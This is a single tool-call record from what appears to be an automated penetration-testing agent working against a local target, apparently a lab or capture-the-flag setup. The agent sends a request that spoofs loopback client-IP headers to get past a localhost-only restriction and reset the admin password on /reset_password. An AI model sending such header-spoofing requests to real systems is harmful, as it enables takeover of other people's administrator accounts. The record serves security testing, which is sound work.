# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试IP变体和Forwarded头绕过/reset_password本地限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if any variant bypasses 403","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-Forwarded-For: ::1\nX-Real-IP: ::1\nForwarded: for=\"::1\";host=localhost\nClient-IP: 127.0.0.1\nX-Client-IP: 127.0.0.1\nTrue-Client-IP: 127.0.0.1","keyword":"password","method":"GET","query-params":"username=admin\u0026newpassword=AdminNewPass123!","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/reset_password"},"human_readable_thought":"测试IP变体和Forwarded头绕过/reset_password本地限制","identifier":"reset_pwd_ip_variants_test","next_movements":[{"id":"reset_pwd_ip_variants","op":"doing"}]}
```

